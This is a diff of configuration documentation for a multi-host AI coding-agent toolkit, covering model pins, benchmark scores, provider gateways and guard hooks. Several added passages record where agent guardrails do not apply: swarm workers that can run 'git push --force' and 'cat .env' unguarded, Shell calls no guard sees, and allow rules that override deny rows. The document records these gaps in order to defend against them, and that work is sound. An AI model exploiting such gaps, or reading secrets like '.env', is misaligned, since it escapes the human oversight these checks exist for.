 | OpenCode Zen / Go (OpenCode-native gateways) | `curl https://models.dev/api.json` — read providers `.opencode` (Zen) and `.["opencode-go"]` (Go) `.models` | models.dev is the source of truth, not `/zen/v1/models`. The REST catalog `curl https://opencode.ai/zen/v1/models` returns only the Zen catalog and cannot see Go-only models (`minimax-m3`, `qwen3.7-plus`/`qwen3.7-max`, …), so it must not be used to curate the Go column. Two distinct providers: `opencode` (name "OpenCode Zen", api `https://opencode.ai/zen/v1`) and `opencode-go` (name "OpenCode Go", api `https://opencode.ai/zen/**go**/v1` — nested under `/zen/`). Both auth via `BKIT_OPENCODE_API_KEY`. Tool-call smoke: `POST <api>/chat/completions` with a `tools:` payload (bare model id, e.g. `minimax-m3`). |
@@ -904,7 +912,7 @@ Cache-read prices on the current pins: `deepseek-v4.1-flash` $0.003, `glm-5.3-fl
 
 ### LiveBench 2.0 board — 2026-11-06
 
-Re-probed `https://livebench.ai/data/20261106/table.csv` + `cost.csv` (§ Selecting pins § Sources) on 2026-11-29. The `claude-fable-5.2` and `gpt-6.3-astra` rows were checked on 2026-12-15, and the `deepseek-v4.1-flash-1214` and `gpt-6.2-sol` rows on 2026-12-20. **Pin score** = Long Agentic: 2.0's headline category, weighted 2x in the overall, and the multi-turn long-horizon work every agent runs. **Coding** = a sanity check, never the criterion. 2.0 replaced v1's single Agentic Coding category with seven, each its own task set, so v1 and 2.0 scores do not convert. Never carry a v1 number forward or bridge across the gap.
+Re-probed `https://livebench.ai/data/20261106/table.csv` + `cost.csv` (§ Selecting pins § Sources) on 2026-11-29. The `claude-fable-5.2` and `gpt-6.3-astra` rows were checked on 2026-12-15, and the `deepseek-v4.1-flash-1214`, `gpt-6.1-sol`, `gpt-6.2-sol` and `grok-4.7` rows on 2026-12-20. **Pin score** = Long Agentic: 2.0's headline category, weighted 2x in the overall, and the multi-turn long-horizon work every agent runs. **Coding** = a sanity check, never the criterion. 2.0 replaced v1's single Agentic Coding category with seven, each its own task set, so v1 and 2.0 scores do not convert. Never carry a v1 number forward or bridge across the gap.
 
 **Bars (Claude, 2.0):** opus `claude-opus-5.5` 72.8 · sonnet `claude-sonnet-5.5` 62.5 · haiku `claude-haiku-5.5` 47.9. All three are measured on this release: no bridging, no held-over 5.0 rows.
 
@@ -919,7 +927,7 @@ Re-probed `https://livebench.ai/data/20261106/table.csv` + `cost.csv` (§ Select
 | `claude-opus-5.5` | **72.8** | 87.1 | 83.4 | $1510.52 | — | **opus bar** |
 | `gemini-4-carbon` | **71.8** | 91.0 | 83.3 | $162.99 | 5 | google · or · zen |
 | `gpt-6.2-astra` | **70.8** | 91.9 | 84.9 | $306.42 | 6 | or · zen |
-| `gpt-6.1-sol` | **64.7** | 82.1 | 81.2 | $115.59 | 8 | or · zen |
+| `gpt-6.1-sol` | **64.7** | 82.1 | 81.2 | $115.59 | 6 | or · zen |
 | `gpt-6.2-sol` | **63.6** | 83.7 | 80.3 | $73.33 | 6 | or · zen |
 | `claude-sonnet-5.5` | **62.5** | 77.2 | 76.8 | $1257.99 | — | **sonnet bar** |
 | `gemini-4-hydrogen` | **61.8** | 78.5 | 77.0 | $128.74 | 5 | google · or · zen |
@@ -930,7 +938,7 @@ Re-probed `https://livebench.ai/data/20261106/table.csv` + `cost.csv` (§ Select
 | `qwen4-max` | **46.6** | 69.8 | 73.1 | $101.31 | — | — |
 | `muse-wonder-1.0` | **46.2** | 74.9 | 70.7 | $295.86 | — | or · zen |
 | `deepseek-v4.1-flash-1214` | **45.8** | 81.1 | 72.6 | $15.65 | 62 | or · ollama · zen · go |
-| `grok-4.7` | **45.3** | 73.1 | 67.9 | $615.73 | 5 | or · zen · go |
+| `grok-4.7` | **45.3** | 73.1 | 67.9 | $615.73 | 5 | or · zen · go · cursor |
 | `kimi-k3.1-pro` | **38.7** | 67.8 | 68.7 | $109.69 | 2 | or · go |
 | `mimo-v2.6-pro` | **36.4** | 64.5 | 66.1 | $15.96 | 5 | or · go |
 | `kimi-k3` | **36.0** | 53.1 | 65.0 | $318.18 | 30 | or · zen · go · ollama |
@@ -948,7 +956,7 @@ Re-probed `https://livebench.ai/data/20261106/table.csv` + `cost.csv` (§ Select
 
 **One release is a weak signal.** `kimi-k3` read 42.8 on `20261014` and 26.4 on `20261025` for the same category, so a re-pin takes a second release as corroboration unless the gap exceeds the bar's margin. `$` is LiveBench's own direct-vendor basis. A gateway pin is billed at the gateway's price (Zen `deepseek-v4.1-flash` $0.12/$0.48 at 60% off its $0.30/$1.20 rate, Go $0.15/$0.60 doubled at peak hours, `gemini-4-argon` $2/$10 on both gateways).
 
-**Unmeasured on 2.0:** `composer-2.5` and `cursor-grok-4.5-high` (Cursor), `gemini-3.8-pro` (Google / Antigravity). Their pins are catalog choices, not scored ones.
+**Unmeasured on 2.0:** `composer-2.5` (Cursor), `gemini-3.8-pro` (Google / Antigravity). Their pins are catalog choices, not scored ones.
 
 **Two presets, one budget.**
 
@@ -988,7 +996,7 @@ Cells show pin · score · $/task. Deltas are against that column's target. Key
 | --- | --- | --- | --- | --- | --- |
 | `claude` | `claude-opus-5-5` 72.8 — the bar | `claude-sonnet-5-5` 62.5 — the bar | `claude-haiku-5-5` 47.9 — the bar | (opus) | Pins are 5.5 ($4/$20 opus, $2/$10 sonnet, $0.10/$0.50 haiku, 1M context). Targets are the 5.5 scores on the 2026-11-06 2.0 board: `claude-opus-5-5` **72.8**, `claude-sonnet-5-5` **62.5**, `claude-haiku-5-5` **47.9**. |
 | `openrouter` | `deepseek/deepseek-v4.1-flash-1214` 45.8 · $15.65 (-27.0) | same (-16.7) | `z-ai/glm-5.3-flash` 20.7 · $26.84 (-27.2) | `openai/gpt-6.1-sol` 64.7 · $115.59 (-8.1) | Aggregator; broad catalog to re-pin from. Opus+sonnet collapse on V4.1 Flash (the 45.8 workhorse sits 27.0 under the 72.8 opus bar). **Dated `1214` snapshot pinned** — the undated alias is frozen on the 2026-09-10 snapshot and does not float. Haiku = GLM-5.3 Flash — 27.2 under the bar and dearer per task than V4.1 Flash ($26.84 vs $15.65); no agent runs the haiku tier. Key gates = GPT-6.1 Sol (§ Budget band). V4.1 Flash and GLM-5.3 Flash auto-cache. |
-| `cursor` | `cursor-grok-4.5-high` **n/m** | `composer-2.5` **n/m** | `composer-2.5` **n/m** | (opus) | Ceiling is grok-4.5 — no Cursor model reaches the opus target, which is the correct outcome, not a gap. `composer-2.5` is the one unresolved cell in the matrix: vendor-claimed ~ Opus 4.7, never on LiveBench. Probe or override before relying on it for sonnet-tier work. Haiku stays `composer-2.5` too, because `cursor-grok-4.5-high` costs about 8x as much and neither is measured on 2.0. |
+| `cursor` | `grok-4.7-{effort}` 45.3 · $615.73 (-27.5) | `composer-2.5` **n/m** | `composer-2.5` **n/m** | (opus) | Ceiling is grok-4.7 — no Cursor first-party model reaches the opus target, which is the correct outcome, not a gap. `composer-2.5` is the one unresolved cell in the matrix: vendor-claimed ~ Opus 4.7, never on LiveBench. Probe or override before relying on it for sonnet-tier work. Haiku stays `composer-2.5` too, because `grok-4.7` costs about 8x as much. |
 | `ollama` (cloud) | `deepseek-v4.1-flash:1214` 45.8 · $15.65 (-27.0) | same (-16.7) | `deepseek-v4.1-flash:1214` 45.8 · $15.65 (-2.1) | `deepseek-v4.1-flash:1214` 45.8 · $15.65 (-27.0) | **Whole column needs a paid Ollama plan.** **No model variants** — the ollama provider builds catalog entries with none, so bkit omits `variant:` on this column (2.0 would reject it); agents run at OpenCode's default reasoning. Every tier and the key gates collapse on V4.1 Flash (the 45.8 workhorse sits 27.0 under the 72.8 opus bar) — nothing stronger in the catalog. The free `qwen3.5:397b` / `gpt-oss:20b` are unmeasured — free-tier users re-pin in `prompts.md` § Model Overrides and accept unverified quality. |
 | `opencode-zen` | `opencode/deepseek-v4.1-flash` 45.8 · $15.65 (-27.0) | same (-16.7) | `opencode/glm-5.3-flash` 20.7 · $26.84 (-27.2) | `opencode/gpt-6.1-sol` 64.7 · $115.59 (-8.1) | Opus+sonnet skip `kimi-k2.7-code` (unmeasured on 2.0): OpenCode 2.0 hard-errors on a `variant:` the model does not expose, and `kimi-k2.7-code` exposes none. The undated V4.1 Flash slug serves the `1214` build the 45.8 board row measures (Zen `/zen/v1/models` `canonical_id`, checked 2026-12-20). It carries variants (`low/high/max`); **Zen bills it at $0.12/$0.48**, 60% off its $0.30/$1.20 rate. Haiku = GLM-5.3 Flash. Key gates = GPT-6.1 Sol. Existence-validated via models.dev. |
 | `opencode-go` | `opencode-go/deepseek-v4.1-flash` 45.8 · $15.65 (-27.0) | same (-16.7) | `opencode-go/deepseek-v4.1-flash` 45.8 · $15.65 (-2.1) | `opencode-go/gemini-4-argon` 58.5 · $159.75 (-14.3) | Budget open-weight plan. The undated V4.1 Flash slug serves the `1214` build, as on Zen (OpenCode's Go console page, checked 2026-12-20). Key gates = Gemini 4 Argon — Go serves no GPT-6.1 Sol or newer Gemini 4 (checked 2026-11-29); Argon is its strongest model under the cap. `minimax-m3`/`qwen3.7-plus` are not pinned: neither is measured on the 2.0 board. Prefer pins inside the Go 5h window. DeepSeek models need the workspace privacy setting on "Global regions". |
@@ -1009,7 +1017,7 @@ The current cloud OpenAI-compatible pins are existence-validated only (`prompts.
 
 `Provider` = host / install key (`cursor`, `google`, `openrouter`, `ollama`, …). Install merges overrides over defaults (the override wins). To select `gemini-4-carbon` intentionally for specific Antigravity roles, add `| <agent> | google | gemini-4-carbon |` and re-run `bkit install --antigravity`; `applyAntigravityPrompt` clamps `xhigh` roles on Carbon to `high`. Claude reads frontmatter, and is not overridable via the table yet.
 
-**Cursor API-credit restore:** when you have third-party / additional API credits and want Claude Opus on Cursor workflows, use the paste block in `prompts.md` § Model Overrides (Claude-opus-tier → `claude-opus-5-thinking-high`). That is the only way to put a Claude opus-tier model on Cursor (the first-party pins are unmeasured on 2.0, so the gap is not quantified). Sonnet-tier agents stay on the shipped Composer / Grok (correct under per-tier targeting, not a shortfall) unless you opt into `gpt-5.6-sol-high`. Every orchestrator uses the session model (set at launch), not the override table.
+**Cursor API-credit restore:** when you have third-party / additional API credits and want Claude Opus on Cursor workflows, use the paste block in `prompts.md` § Model Overrides (Claude-opus-tier → `claude-opus-5-5`). That is the only way to put a Claude opus-tier model on Cursor (`grok-4.7` sits 27.5 under the opus bar). Sonnet-tier agents stay on the shipped Composer / Grok (correct under per-tier targeting, not a shortfall) unless you opt into `claude-sonnet-5-5` or `gpt-6.1-sol`. Every orchestrator uses the session model (set at launch), not the override table.
 
 ---
 
@@ -1077,7 +1085,7 @@ A full test gate runs for minutes, and a gate that waits for the machine-wide te
 | --- | --- | --- | --- | --- |
 | Claude | `Bash`: two minutes by default; Claude may ask for up to ten (`BASH_DEFAULT_TIMEOUT_MS`, `BASH_MAX_TIMEOUT_MS`) | Moved to the background and kept running (off under `CLAUDE_CODE_DISABLE_BACKGROUND_TASKS=1` and in bare mode); `run_in_background: true` starts it there. An unattended session (`-p`, Agent SDK, CI, cloud) stops a background command after 30 minutes by default and 2 hours at most; a local session never stops one | Yes: Claude is re-invoked when the command exits and reads its output file | `1200`, shipped in `.claude/settings.json` `env`: a 20-minute wait plus a 10-minute gate stays inside the unattended 30-minute cap |
 | Codex | `exec_command` under unified exec (`features.unified_exec`, on by default) returns after its yield time while the process keeps running as a resumable session | The model reads on with `write_stdin` polls, each at most `background_terminal_max_timeout` (300000 ms by default); managed requirements can turn the resumable path off | No: the model polls | unset → 60 s, then exit 81 and a re-run |
-| Antigravity | `run_command` returns after `WaitMsBeforeAsync` | Continues as a background task; `manage_task` (`list`, `kill`, `status`, `send_input`) polls it, and the Stop hook's `fullyIdle` stays `false` while one runs | No: the agent polls | unset → 60 s, then exit 81 and a re-run |
+| Antigravity | `run_command` returns after `WaitMsBeforeAsync` | Continues as a background task; `manage_task` (`list`, `kill`, `status`, `send_input`) polls it, and the Stop hook's `fullyIdle` stays `false` while one runs | Yes on App 2.41.3: a finished background command wakes the agent with a `MESSAGE_PRIORITY_HIGH` message; the agent can also poll | unset → 60 s, then exit 81 and a re-run |
 | Cursor | No documented limit for the agent terminal; the CLI's Shell Mode stops a command after 30 seconds | Not documented | Not documented | unset → 60 s, then exit 81 and a re-run |
 | OpenCode | `bash` runs in the foreground until the call's timeout | Stopped; no background option | No | unset → 60 s, then exit 81 and a re-run |
 
@@ -1108,7 +1116,7 @@ Every supported host offers a question tool in at least some interactive session
 
 ## Tool name parity
 
-Subagent `tools:` and command bodies use the Claude spelling (`Bash`, `Edit`, `Read`, etc.). Cursor uses different identifiers (`terminal`, `edit_file`, `read_file`, `apply_diff`). T3 (`applyT3`, `.bkit/core/engine/render/hosts.ts`) passes `tools:` through unchanged, with no name mapping. Cursor CLI 2026.10.01 does not enforce `tools:` (measured, § Architectural note — `readonly` reconciled), so the spelling has no effect there.
+Subagent `tools:` and command bodies use the Claude spelling (`Bash`, `Edit`, `Read`, etc.). Cursor uses different identifiers (`terminal`, `edit_file`, `read_file`, `apply_diff`); Grok Build 2.0.25 calls its shell tool `Shell`, which a Claude `Bash` matcher never takes (§ Guardrails). T3 (`applyT3`, `.bkit/core/engine/render/hosts.ts`) passes `tools:` through unchanged, with no name mapping. Cursor CLI 2026.10.01 does not enforce `tools:` (measured, § Architectural note — `readonly` reconciled), so the spelling has no effect there.
 
 ---
 
@@ -1121,7 +1129,10 @@ Every deliberate non-parity boundary across the five supported hosts is listed h
 | --- | --- | --- | --- |
 | Cursor | Local databases and transcripts store no per-call token counts and no per-call timestamps (chat start and end only) | `outcome.context`, `outcome.usage` and live compaction size are absent; `time.split.idle` stays `null` | § Context compaction, `.bkit/jsonl.md` |
 | Cursor, Codex | Per-agent `tools:` allowlists are not enforced at runtime | Safety relies on guardrails and GateGuard | § Codex CLI — three deviations, § Architectural note — `readonly` reconciled |
+| OpenCode | Subagent `tools:` compile to allow rules placed after the project's `ask` / `deny` rows, and the last match wins | A subagent's `bash` / `read` entries override those rows | § Frontmatter |
 | Codex, OpenCode, Antigravity | Hooks cannot show an interactive `ask` prompt | Refused-once commands run on identical retry; production commands stay hard-denied | § Guardrails |
+| Antigravity | App `swarm` workers run no workspace-plugin hook | A worker gets no rules advisory, guardrails, GateGuard or ReadGuard; only Antigravity's own Permission Grants stop it | § Antigravity — installs as a workspace plugin |
+| Cursor (Grok Build CLI) | Runs `.claude/agents/` and `.claude/settings.json` hooks through its Claude compatibility layer, loads no `.cursor/agents/`, ignores `ask` rows in `.cursor/cli.json`, and runs `.cursor/hooks.json` only with the user-level `cursor_hook_entries` | No bkit guard sees a `Shell` call | § Guardrails, § Cursor model catalog |
 | Claude, Codex | CLI-first hosts launched from a `direnv`-active terminal | No `bkit claude` or `bkit codex` GUI launcher verb; Dock-launched desktop apps use the `launchd` tip | § macOS GUI-isolation |
 | Codex, OpenCode, Antigravity | No cloud session-start issue-injection hook (`LINEAR_ISSUE_ID` / `GITHUB_ISSUE_ID`); OpenCode has no `SessionStart` event | No `bkit-preflight.sh` tracker guard (all three deliver the rules-read advisory via `bkit-rules.*`; `bkit-cloud.yml` gates in `bkit_gate`) | `.bkit/cloud.md` § Session guard per tracker |
 | OpenCode | No separate global permission-mode preset outside its permission rules (`permission` map / `permissions` array) | User-level alignment checks inspect permission `ask` rules only | § Guardrails |
@@ -1149,6 +1160,7 @@ The Cursor API and frontmatter churn. Confirm these before any change that depen
 - Cursor model IDs in § Cursor model catalog still exist, and are not superseded.
 - Cursor `readonly: true` semantics: file writes only, or bash / terminal too.
 - Cursor tool-name parity (`Bash` vs `terminal`, `Edit` vs `edit_file`, etc.).
-- Cursor `Task` resolution: `/<name>` → `.cursor/agents/<name>.md` (mirrors Claude `Agent` `@<name>` → `.claude/agents/<name>.md`).
+- Cursor `Task` resolution: `/<name>` → `.cursor/agents/<name>.md` in Cursor IDE (mirrors Claude `Agent` `@<name>` → `.claude/agents/<name>.md`); Grok Build resolves `.claude/agents/<name>.md` instead (§ Cursor model catalog).
+- Grok Build `cursor_hook_entries` default and the hook matchers it accepts (§ Guardrails).
 - Cursor agent terminal: whether a command past the call's limit is stopped, moved to the background or reported on exit (§ Long-running shell commands: undocumented today).
 - `AGENTS.md` adoption: when all hosts read it natively, the redirects (`CLAUDE.md`, `.cursor/rules/bkit-rules.mdc`) can shrink.

### .bkit/providers.md
diff --git a/.bkit/providers.md b/.bkit/providers.md
index 68a4cf67b..31aaba64d 100644
--- a/.bkit/providers.md
+++ b/.bkit/providers.md
@@ -26,7 +26,7 @@
 | Cursor | derived | `.cursor/agents/` | `.cursor/commands/` | `.cursor/settings.json` + `.cursor/environment.json` + `.cursor/Dockerfile` (templates, `.bkit/templates.md`) | `.cursor/hooks/` (registered in `.cursor/hooks.json`) | `bkit install --cursor` |
 | OpenCode | additive (opt-in) | `.opencode/agents/` | `.opencode/commands/` | `.opencode/opencode.json` | `.opencode/plugin/bkit-gateguard.js` + `.opencode/plugin/bkit-guardrails.js` + `.opencode/plugin/bkit-readguard.js` + `.opencode/plugin/bkit-rules.js` (tool execute hooks) | `bkit install --opencode=<provider>` |
 
-**Two axes — host != provider.** A **host** is the program that reads what bkit writes, and its dir identifies it (`.claude/`, `.codex/`, `.cursor/`, `.opencode/`, `.agents/plugins/bkit/` for Antigravity). A **provider** is the gateway the tokens are bought through. Model IDs differ per provider, so `prompts.md` § Models has one column per provider, and a shared provider gets one column, never two. Thinking depth differs per host, because the host's config format sets the field name and the ladder (`effort:` on claude / cursor, a `variant:` field on OpenCode, `model_reasoning_effort` on codex), so § Effort has one column per host. Neither table grows as hosts x providers.
+**Two axes — host != provider.** A **host** is the program that reads what bkit writes, and its dir identifies it (`.claude/`, `.codex/`, `.cursor/`, `.opencode/`, `.agents/plugins/bkit/` for Antigravity). A **provider** is the gateway the tokens are bought through. Model IDs differ per provider, so `prompts.md` § Models has one column per provider, and a shared provider gets one column, never two. Thinking depth differs per host, because the host's config format sets the field name and the ladder (`effort:` on claude, the model-ID suffix on cursor, a `variant:` field on OpenCode, `model_reasoning_effort` on codex), so § Effort has one column per host. Neither table grows as hosts x providers.
 
 **Spend order: subscriptions first, metered overflow second.**
 
@@ -55,7 +55,7 @@ A host with a subscription has a pinned provider and a flag that takes no value
 | Workflows = skills, invoked `$bkit-design` | no project-scoped command surface: custom prompts are `~/.codex/prompts` only, not repo-shared, deprecated for skills (upstream declined repo-scoped prompts). bkit renders `.agents/skills/bkit-<workflow>/SKILL.md`, on Codex's skill path (`$REPO_ROOT/.agents/skills`), appending `(Codex)` to each skill's description, opening the body with a redirect banner pointing Antigravity sessions to `.agents/plugins/bkit/skills/bkit-<workflow>/SKILL.md`, and rewriting subagent invocations to `spawn_agent` with `fork_turns: "none"` (§ Subagent invocation). This path is Codex's; Antigravity ships its own skills in a plugin (`.agents/plugins/bkit/skills/`). |
 | `tools:` not enforced | No per-agent tool allowlist upstream. `sandbox_mode` cannot substitute, because every bkit agent is write-capable, so all would be `workspace-write`. Each agent gets the full built-in tool set regardless of declared `tools:`. GateGuard still gates, as everywhere. |
 
-> **GateGuard needs the `.codex/` layer trusted.** Codex loads project-local hooks only once that layer is trusted. Until then the hook is installed but never fires, so its presence proves nothing. The same holds for `bkit-guardrails.cjs`.
+> **GateGuard needs the `.codex/` layer trusted.** Codex loads project-local hooks only once that layer is trusted. Until then the hook is installed but never fires, so its presence proves nothing. The same holds for `bkit-guardrails.cjs`. On CLI 0.179.0 trust takes two prompts, folder trust and then `Review 7 hooks`, stored in `~/.codex/config.toml` as `[projects."<repo>"].trust_level` and one `trusted_hash` per hook.
 >
 > **Codex hooks cannot prompt.** Codex parses a hook's `permissionDecision: "ask"` but does not implement it: an ask is recorded as an error, and the call proceeds, so `bkit-guardrails.cjs` blocks the hard-deny tier for real and refuses the refused-once tier once: the first call of a recoverable command (a main-checkout `git reset`, `git stash push`, a branch switch) is denied with the advice as the reason, and the identical retry in the same session runs and is logged privately (§ Guardrails). The hook has no prompt, so the production tier (`main`, release tags, `gh release create` / `gh release delete`, `gh pr merge`) is a hard deny on every call: the agent asks the human to run it in their own terminal. `.bkit/core/engine/install/modules/index.integration.test.ts` asserts this. Codex's own rules files can prompt: a `prefix_rule` in `.codex/rules/*.rules` takes `decision = "allow"`, `"prompt"` or `"forbidden"`. Rules are experimental and load only once the `.codex/` layer is trusted. bkit writes `.codex/rules/bkit.rules`, which holds only the hard-deny shell rows as `decision = "forbidden"` prefix rules, so Codex refuses them even when the hook is missing; like the hooks, the file loads only once the layer is trusted (§ Permissions / auto-approve, `Shell / destructive` row).
 
@@ -94,7 +94,7 @@ network.enabled = true
 | --- | --- |
 | Install layout | the whole host is a workspace plugin at `.agents/plugins/bkit/` (`plugin.json` + `skills/` + `agents/` + `hooks.json` + `hooks/`) — Antigravity's own packaging surface, activated per project. `.agents/` root stays the dedicated Codex install. Optional `"$schema"` in `plugin.json` and `"statusMessage"` on hook entries in `hooks.json` are ignored by Antigravity and kept harmlessly. |
 | Workflows = skills at `.agents/plugins/bkit/skills/bkit-<workflow>/SKILL.md` | Antigravity auto-discovers a workspace plugin's `skills/`, and each plugin skill appends `(Antigravity)` to its description. Codex's workflow skills stay at `.agents/skills/bkit-*/` with `(Codex)` descriptions and a top-of-file redirect banner pointing Antigravity sessions to `.agents/plugins/bkit/skills/`; with both hosts installed Antigravity's selector lists both sets (accepted; `antigravity-codex-skill-overlap` advisory names which to pick). |
-| Prompt files + native `invoke_subagent` / `swarm` | prompts at `.agents/plugins/bkit/agents/*.md` — frontmatter `name`/`description`, model pin from § Models `Google` column (defaulting all 40 roles to `gemini-4-neon`, with `gemini-4-carbon` and `gemini-4-hydrogen` available via `google` overrides), `effort` from § Effort `Antigravity` column (clamped to each model's top rung), `tools:` respelled to Antigravity tool names. Antigravity custom-agent frontmatter accepts only model tiers (`inherit\|flash_lite\|flash\|pro`), rejects specific model IDs (`gemini-4-*`), and defaults to read-only when `tools:` is omitted; furthermore `Model: "pro"` resolves to `gemini-4-hydrogen-tiered-xhigh` (a downgrade from Carbon and Neon). `agy agents` therefore prints empty, while `.agents/plugins/bkit/agents/*.md` remain read-by-path role prompts. Workflow skills use one effective-pin delegation rule across fresh dispatches, retries and re-asks: resolve `model:` and `effort:` from `.agents/plugins/bkit/agents/<name>.md` with any explicit dispatch pin taking precedence; spawn privately via `invoke_subagent` (`TypeName: "self"`, `Workspace: "inherit"`, `Model: "inherit"`) only when the session matches both model and effort; otherwise spawn via the `swarm` tool (`action: "add"`, `model: "<model>-<effort>"`, `workspace: "inherit"`, repeating `<model>-<effort>` in the brief, then `kill` once reported), and if `swarm` is unavailable report which `<model>-<effort>` could not be started and leave the role pending instead of silently falling back. Each spawned subagent reads and follows its `.agents/plugins/bkit/agents/<name>.md` prompt file in a fresh conversation with no parent history, its own `conversationId`, and the active IDE or App 2.0 tool set plus MCP servers. `run_command` starts every call in a fresh shell (no persistent `cd`), so workflow skills rewrite the persistent-cwd note and instruct worktree commands to prefix `cd "{WORKTREE_PATH}" && ...`. |
+| Prompt files + native `invoke_subagent` / `swarm` | prompts at `.agents/plugins/bkit/agents/*.md` — frontmatter `name`/`description`, model pin from § Models `Google` column (defaulting all 40 roles to `gemini-4-neon`, with `gemini-4-carbon` and `gemini-4-hydrogen` available via `google` overrides), `effort` from § Effort `Antigravity` column (clamped to each model's top rung), `tools:` respelled to Antigravity tool names. Antigravity custom-agent frontmatter accepts only model tiers (`inherit\|flash_lite\|flash\|pro`), rejects specific model IDs (`gemini-4-*`), and defaults to read-only when `tools:` is omitted; furthermore `Model: "pro"` resolves to `gemini-4-hydrogen-tiered-xhigh` (a downgrade from Carbon and Neon). `agy agents` therefore prints empty, while `.agents/plugins/bkit/agents/*.md` remain read-by-path role prompts. Workflow skills use one effective-pin delegation rule across fresh dispatches, retries and re-asks: resolve `model:` and `effort:` from `.agents/plugins/bkit/agents/<name>.md` with any explicit dispatch pin taking precedence; spawn privately via `invoke_subagent` (`TypeName: "self"`, `Workspace: "inherit"`, `Model: "inherit"`) only when the session matches both model and effort; otherwise spawn via the `swarm` tool (`action: "add"`, `model: "<model>-<effort>"`, `workspace: "inherit"`, repeating `<model>-<effort>` in the brief, then `kill` once reported), and if `swarm` is unavailable report which `<model>-<effort>` could not be started and leave the role pending instead of silently falling back. Each spawned subagent reads and follows its `.agents/plugins/bkit/agents/<name>.md` prompt file in a fresh conversation with no parent history, its own `conversationId`, and the active IDE or App 2.0 tool set plus MCP servers. An `invoke_subagent` child runs every bkit hook. A `swarm` worker runs none: on App 2.41.3 it gets no `SessionStart` advisory and no `PreToolUse` guard, so its `git push --force` and `cat .env` run, and only Antigravity's own Permission Grants (`globalPermissionGrants.ask` / `deny`) stop it; their `ask` reaches the coordinator chat. `run_command` starts every call in a fresh shell (no persistent `cd`), so workflow skills rewrite the persistent-cwd note and instruct worktree commands to prefix `cd "{WORKTREE_PATH}" && ...`. |
 | Session + context telemetry | Antigravity 2.0 exports `ANTIGRAVITY_CONVERSATION_ID` and `ANTIGRAVITY_APP_DATA_DIR` (fallback `~/.gemini/antigravity`) to `run_command` subprocesses. `bkit workflows start` records the conversation's `antigravity` `session` fingerprint in `status.jsonl`, and `bkit workflows close` reads `PLANNER_RESPONSE` entries (`input_tokens + cache_read_tokens`, `created_at` in the run window) from `<appDataDir>/brain/<conversationId>/.system_generated/logs/transcript.jsonl` (plus any Antigravity conversation named in the run's `session` rows) into `outcome.context` (`host: "antigravity"`, `byAgent.orchestrator`). Subagent conversations linked to a chat by its spawner field in the `.db` roll up under that chat and are recorded per agent type in `byAgent`; a conversation known only by its transcript has no spawner link, stays its own entry and is not rolled up. |
 
 > **Antigravity tool names differ from Claude's (and across IDE/CLI vs App 2.0).** Prompt frontmatter (`applyAntigravityPrompt` / `antigravityToolsBlock` in `.bkit/core/engine/render/hosts.ts`) maps `Read`→`view_file`, `Write`→`write_to_file`, `Edit`→`replace_file_content`, `Bash`→`run_command`, `Grep`→`grep_search`, `Glob`→`list_dir`, `WebSearch`→`search_web`, `WebFetch`→`read_url`, and keeps `mcp__<server>__<tool>` unchanged. Antigravity App 2.0 names file tools `read_file` (`Path`, `StartLine`, `EndLine`, `ByteOffset`), `write_file` (`Path`) and `edit_file` (`Path`), while Antigravity IDE/CLI uses `view_file` (`AbsolutePath`), `write_to_file` (`TargetFile`), `replace_file_content` (`TargetFile`) and `multi_replace_file_content` (`TargetFile`); both use `run_command` (`CommandLine`).
@@ -196,7 +196,7 @@ The persistent variant is a `RunAtLoad` LaunchAgent plist (`~/Library/LaunchAgen
 | `name` | required | required | required | kebab-case, must match filename. Identical. |
 | `description` | required | required | required | Identical. |
 | `effort` | required (`low` / `medium` / `high` / `xhigh` / `max` — last two model-gated; Opus and Sonnet accept `xhigh`) | emitted from the Cursor column of the effort table in `prompts.md` § Frontmatter Conventions (`applyT3`) | emitted as a separate `variant:` field | `applyOpencodeAgent` reads the § Effort OpenCode column and writes it to `variant:`, not as a `#`-suffix on the model, because 1.x keeps the suffix in its model id and fails lookup. The OpenCode column ceilings out, so `medium` / `high` / `xhigh` / `max`→`max` and `low`→`none`, then `clampOpencodeVariant` clamps that to what the pinned model exposes on the gateway (`prompts.md` § Effort). The ollama gateway omits `variant:` entirely: its provider builds models with no variants, so any variant there is a hard 2.0 error. |
-| `tools` | required (e.g. `[Read, Grep, Glob, Write, Edit, Bash, WebFetch, WebSearch]`) | supported (allowlist) + `disallowedTools` denylist | object map `{ <tool>: true }` | Identity mapping on Cursor (verified), not enforced by Cursor CLI 2026.10.01 (measured: a `tools: [Read]` subagent keeps `Shell` / `Write` / every MCP tool). OpenCode: built-ins lowercased; `mcp__<server>__<tool>` respelled `<server>_<tool>` (`mcp__serena__*` → `serena_*`). |
+| `tools` | required (e.g. `[Read, Grep, Glob, Write, Edit, Bash, WebFetch, WebSearch]`) | supported (allowlist) + `disallowedTools` denylist | object map `{ <tool>: true }` | Identity mapping on Cursor (verified), not enforced by Cursor CLI 2026.10.01 (measured: a `tools: [Read]` subagent keeps `Shell` / `Write` / every MCP tool); not measured on Grok Build 2.0.25, which runs `.claude/agents/` instead (§ Cursor model catalog). OpenCode: built-ins lowercased; `mcp__<server>__<tool>` respelled `<server>_<tool>` (`mcp__serena__*` → `serena_*`). OpenCode 2.6.5 compiles `tools:` into allow rules placed after every `opencode.json` `ask` / `deny` row, and the last match wins, so a subagent's `bash` / `read` entries override those rows. |
 | `permissionMode` | required (`acceptEdits` standard) | not supported | not supported | Drop on Cursor and OpenCode. |
 | `maxTurns` | required | not supported | not supported | Drop on Cursor and OpenCode. |
 | `autoCompactWindow` | rendered from `bkit.autoCompactWindow` (default `300000`) on every `bkit-*` agent | not supported | not supported | Claude-only (omitted in prompt sources; rendered at install and upgrade from `package.json` `bkit.autoCompactWindow`, default `300000`). Other hosts: § Context compaction. |
@@ -215,29 +215,29 @@ Cursor model assignment: § Models below. It is a per-agent lookup, not derived
 
 ## Models
 
-> **Effort vs model — different mechanisms.** On Claude, `effort: low|medium|high|xhigh` sets the thinking budget on the pinned model. On Cursor, each agent has an explicit `model:`, and the agents use a diversity of native-pool models (`cursor-grok-4.5-high` / `composer-2.5`, with no API-pool defaults). The per-agent model assignment is canonical: derive Cursor's `model` from `prompts.md` § Models, not from `effort` alone.
+> **Effort vs model — different mechanisms.** On Claude, `effort: low|medium|high|xhigh` sets the thinking budget on the pinned model. On Cursor, each agent has an explicit `model:`, and the agents use a diversity of native-pool models (`grok-4.7-{effort}` / `composer-2.5`, with no API-pool defaults). Cursor ignores `effort:` when it resolves a subagent's model, so Grok cells carry the effort as an ID suffix (`grok-4.7-medium`, `-high`, `-xhigh`). The per-agent model assignment is canonical: derive Cursor's `model` from `prompts.md` § Models, not from `effort` alone.
 
 ### Cursor model catalog
 
